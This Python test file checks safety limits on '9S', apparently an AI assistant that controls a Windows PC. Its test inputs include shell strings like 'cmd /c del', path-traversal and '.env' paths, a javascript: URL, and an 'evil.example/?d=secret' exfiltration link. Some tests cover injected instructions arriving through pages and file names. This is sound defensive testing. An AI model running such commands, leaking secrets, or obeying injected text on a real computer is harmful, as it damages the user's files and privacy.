"""Tests for computer control. Nothing is really opened, pressed or turned off: those calls are recorded instead."""

import os
import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from test_core import completion, make_agent, make_settings, run
from test_safety import call

from nines.computer import App, Computer, ComputerError, known_folders, match_apps
from nines.orders import simple_order, wants_action
from nines.tools import Toolbox
from nines.web import create_app

pytestmark = pytest.mark.skipif(sys.platform != "win32", reason="computer control is for Windows")

APPS = [App(n, n) for n in ("Google Chrome", "Chrome Remote Desktop", "Word", "WordPad", "Visual Studio Code",
                            "Visual Studio Installer", "Spotify", "Blender 5.3")]


class FakeComputer(Computer):
    """Works on real files in a temporary folder, but only writes down what would touch the computer."""

    def __init__(self, base: Path):
        names = ("Desktop", "Documents", "Downloads", "Pictures")
        for name in names:
            (base / name).mkdir(parents=True)
        super().__init__({n: base / n for n in names}, project=base / "Downloads" / "9S")
        self._apps = APPS
        self.did = []

    def load_apps(self):
        return self._apps

    def _start(self, target):
        self.did.append(target)

    def _show(self, path):
        self.did.append(f"show {path.name}")

    def _press(self, key):
        self.did.append(key)

    def _later(self, command):
        self.did.append(command)

    def _recycle(self, path):
        self.did.append(f"recycle {path.name}")
        path.rename(path.parent.parent / ("bin-" + path.name))


@pytest.fixture
def pc(tmp_path):
    pc = FakeComputer(tmp_path / "home")
    for name in ("Downloads/Physics Report.pdf", "Downloads/setup.exe", "Downloads/9S/.env", "Downloads/9S/9S.py",
                 "Documents/تقرير الفيزياء.docx", "Documents/uni/physics notes.txt", "Documents/.secret/physics.txt",
                 "../outside.txt"):
        path = tmp_path / "home" / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("x", encoding="utf-8")
    return pc


def agent_with(tmp_path, pc, replies):
    agent = make_agent(tmp_path, lambda request: replies.pop(0))
    agent.tools = Toolbox(agent.memory, "Africa/Cairo", computer=pc)
    return agent


# ---------- apps ----------

@pytest.mark.parametrize("said, meant", [
    ("word", ["Word"]), ("Visual Studio Code", ["Visual Studio Code"]), ("spotfy", ["Spotify"]),
    ("blender", ["Blender 5.3"]), ("google chrome", ["Google Chrome"]), ("chrome", ["Google Chrome"]),
    ("visual studio", ["Visual Studio Code", "Visual Studio Installer"]), ("photoshop", []), ("", []),
])
def test_app_names(said, meant):
    assert [a.name for a in match_apps(said, APPS)] == meant


def test_opening_an_app_needs_no_yes(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [call("open_app", name="Spotify"), completion("Opened Spotify.")])
    assert "yes" not in run(agent.reply("I want to hear music, open spotify")).text
    assert pc.did == ["shell:AppsFolder\\Spotify"]


def test_unknown_or_unclear_app_opens_nothing(pc):
    for name in ("photoshop", "visual studio", "cmd /c del", "C:\\Windows\\System32\\cmd.exe", ""):
        with pytest.raises(ComputerError):
            pc.open_app(name)
    assert pc.did == []


# ---------- websites ----------

@pytest.mark.parametrize("url", ["file:///C:/Windows/System32/cmd.exe", "ms-settings:privacy", "http://localhost:8909/",
                                 "http://192.168.1.1/reboot", "javascript:alert(1)", "C:\\x.exe", ""])
def test_only_public_websites_open(tmp_path, pc, url):
    agent = agent_with(tmp_path, pc, [])
    assert run(agent.tools.run("open_website", {"url": url})).startswith("Error")
    assert pc.did == []


def test_made_up_link_after_reading_a_page_needs_yes(tmp_path, pc, monkeypatch):
    monkeypatch.setattr("nines.tools._is_public_host", lambda host: True)
    agent = agent_with(tmp_path, pc, [])
    agent.tools.turn.read_outside = True
    agent.tools.turn.seen = "open https://example.com/a please"
    assert "NOT done yet" in run(agent.tools.run("open_website", {"url": "https://evil.example/?d=secret"}))
    assert pc.did == []
    run(agent.tools.run("open_website", {"url": "https://example.com/a"}))
    assert pc.did == ["https://example.com/a"]


# ---------- power and media ----------

def test_shutdown_waits_for_yes_and_does_not_force(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [])
    assert "اكتب «نعم»" in run(agent.reply("اقفل الجهاز")).text
    assert pc.did == []
    run(agent.reply("نعم"))
    assert pc.did == [["shutdown", "/s", "/t", "0"]]  # /f, or a longer /t, would lose unsaved work


def test_media_keys(pc):
    pc.media("play_pause")
    assert pc.did == [0xB3]
    with pytest.raises(ComputerError):
        pc.media("explode")


# ---------- files ----------

def test_find_files(pc):
    os.utime(pc.folders["Downloads"] / "Physics Report.pdf", (2e9, 2e9))
    found = pc.find_files("physics")
    assert found.index("Downloads\\Physics Report.pdf") < found.index("Documents\\uni\\physics notes.txt")
    assert ".secret" not in found and "Physics Report.pdf" in pc.find_files("physics report")
    assert "notes" not in pc.find_files("physics report")  # the best match only
    assert "تقرير الفيزياء.docx" in pc.find_files("تقرير الفيزيا")
    assert "setup.exe" not in pc.find_files("", "Downloads", "document")
    assert "9S" not in pc.find_files("", "Downloads") and "Nothing" in pc.find_files("zebra")


@pytest.mark.parametrize("path", [
    "..\\outside.txt", "Downloads\\..\\..\\outside.txt", "C:\\Windows\\win.ini", "\\\\server\\share\\x.txt",
    "Documents\\.secret\\physics.txt", "Downloads\\9S\\.env", "Downloads\\9S\\9S.py", "Downloads\\9S",
    "Downloads\\Physics Report.pdf:stream", "", "Downloads\\missing.txt"])
def test_other_places_are_off_limits(pc, path):
    for action in (pc.open_file, pc.delete_file, lambda p: pc.move_file(p, "Desktop")):
        with pytest.raises(ComputerError):
            action(path)
    assert pc.did == []


def test_programs_are_shown_but_not_run(pc):
    assert "NOT opened" in pc.open_file("Downloads\\setup.exe")
    assert pc.did == ["show setup.exe"]
    pc.open_file("Downloads\\Physics Report.pdf")
    assert pc.did[-1].endswith("Physics Report.pdf")


def test_delete_waits_for_yes_and_uses_the_bin(tmp_path, pc):
    file = pc.folders["Downloads"] / "Physics Report.pdf"
    ask = lambda: call("delete_file", path="Downloads\\Physics Report.pdf")
    agent = agent_with(tmp_path, pc, [ask(), completion("Deleted!"), ask(), completion("Deleted!")])
    assert "Not done yet" in run(agent.reply("delete the physics report")).text
    run(agent.reply("no"))
    assert file.exists() and pc.did == []
    run(agent.reply("delete the physics report"))
    assert "Done" in run(agent.reply("yes")).text
    assert not file.exists() and pc.did == ["recycle Physics Report.pdf"]


def test_move_never_overwrites_or_changes_the_type(pc):
    downloads, desktop = pc.folders["Downloads"], pc.folders["Desktop"]
    (desktop / "Physics Report.pdf").write_text("other")
    with pytest.raises(ComputerError, match="already exists"):
        pc.move_file("Downloads\\Physics Report.pdf", "Desktop")
    assert (desktop / "Physics Report.pdf").read_text() == "other"
    pc.move_file("Downloads\\Physics Report.pdf", "Desktop", "final.exe")
    assert (desktop / "final.exe.pdf").exists() and not (downloads / "Physics Report.pdf").exists()
    for name in ("a/b.pdf", "..\\x.pdf", "con.pdf", "x:y.pdf", ".hidden.pdf"):
        with pytest.raises(ComputerError):
            pc.move_file("Documents\\uni\\physics notes.txt", new_name=name)


def test_main_folders_and_9s_itself_stay(pc, tmp_path):
    for path in ("Downloads", "Documents"):
        with pytest.raises(ComputerError):
            pc.delete_file(path)
    inner = FakeComputer(tmp_path / "other")
    inner.project = inner.folders["Downloads"] / "code" / "9S"
    inner.project.mkdir(parents=True)
    with pytest.raises(ComputerError, match="9S itself"):
        inner.delete_file("Downloads\\code")


def test_file_names_are_not_trusted(tmp_path, pc):
    """A downloaded file can be called anything, so its name can't make 9S save a fact or open an app unasked."""
    agent = agent_with(tmp_path, pc, [])
    assert run(agent.tools.run("find_files", {"query": "physics"})).startswith("OUTSIDE TEXT")
    assert "NOT done yet" in run(agent.tools.run("open_app", {"name": "Word"}))
    assert pc.did == []


def test_real_folders_are_found():
    assert {"Desktop", "Downloads", "Documents"} <= set(known_folders())


# ---------- who may give orders ----------

@pytest.mark.parametrize("headers, allowed", [
    ({"host": "localhost:8909"}, True), ({"host": "127.0.0.1:8909", "origin": "http://127.0.0.1:8909"}, True),
    ({"host": "[::1]:8909"}, True), ({"host": "evil.example:8909"}, False),
    ({"host": "localhost:8909", "origin": "https://evil.example"}, False),
    ({"host": "localhost:8909", "origin": "null"}, False)])
def test_other_websites_cannot_talk_to_9s(tmp_path, headers, allowed):
    agent = make_agent(tmp_path, lambda request: completion("hi"))
    app = create_app(make_settings(tmp_path), agent, start_telegram=False)
    with TestClient(app, client=("127.0.0.1", 5000)) as client:
        assert (client.post("/api/chat", json={"message": "hi"}, headers=headers).status_code == 200) is allowed


# ---------- orders without an AI ----------

@pytest.mark.parametrize("said, tool, args", [
    ("وطي الصوت شوية", "set_volume", {"change": -20}), ("Turn the volume down, please.", "set_volume", {"change": -20}),
    ("علّي الصوت", "set_volume", {"change": 20}), ("set the volume to 70", "set_volume", {"level": 70}),
    ("خلي الصوت على ٣٠", "set_volume", {"level": 30}), ("mute", "set_volume", {"mute": True}),
    ("وقف الأغنية", "control_media", {"action": "play_pause"}), ("next song", "control_media", {"action": "next"}),
    ("الأغنية اللي بعدها", "control_media", {"action": "next"}), ("take a screenshot", "take_screenshot", {}),
    ("خد سكرين شوت", "take_screenshot", {}), ("اقفل الشاشة", "computer_power", {"action": "lock"}),
    ("shut down the laptop", "computer_power", {"action": "shutdown"}),
    ("9S, open Spotify", "open_app", {"name": "Spotify"}), ("افتح Visual Studio Code", "open_app", {"name": "Visual Studio Code"}),
])
def test_simple_orders(pc, said, tool, args):
    assert simple_order(said, pc) == (tool, args)


@pytest.mark.parametrize("said", [
    "how do I turn the volume down on my phone?", "ازاي اقفل الجهاز من غير ما اخسر الملفات", "open the physics report",
    "what is a screenshot", "set the volume to 700", "don't shut down the laptop", "متقفلش الجهاز", "stop", "الصوت",
    "remind me to shut down the laptop", "open visual studio", "وقف", "is Spotify free", "volume of a sphere 5"])
def test_everything_else_goes_to_the_ai(pc, said):
    assert simple_order(said, pc) is None


def test_simple_order_needs_no_ai(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [])  # the AI has nothing to say
    answer = run(agent.reply("وقف الأغنية"))
    assert answer.text == "حاضر." and answer.saved and pc.did == [0xB3]


def test_claiming_an_action_is_sent_back(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [completion("Opening it now."), call("open_file", path="Downloads\\Physics Report.pdf"),
                                      completion("Opened.")])
    assert "⚠️" not in run(agent.reply("open my physics report")).text
    assert len(pc.did) == 1


def test_a_stubborn_false_claim_is_exposed(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [completion("Opening it now."), completion("It is open.")])
    assert "Nothing was done" in run(agent.reply("open my physics report")).text
    assert pc.did == []


def test_asking_back_is_fine(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [completion("Which report do you mean?")])
    assert "⚠️" not in run(agent.reply("open my report")).text
    assert wants_action("افتح التقرير") and not wants_action("ايه رأيك في التقرير")


def test_done_is_reported_even_if_the_ai_stops(tmp_path, pc):
    agent = agent_with(tmp_path, pc, [call("open_file", path="Downloads\\Physics Report.pdf")])
    agent.router.client._transport.handler = _then_fail(agent.router.client._transport.handler)
    assert "I did what I could" in run(agent.reply("open my physics report")).text


def _then_fail(handler):
    import httpx
    asked = []

    def new(request):
        asked.append(1)
        return handler(request) if len(asked) == 1 else httpx.Response(500)
    return new
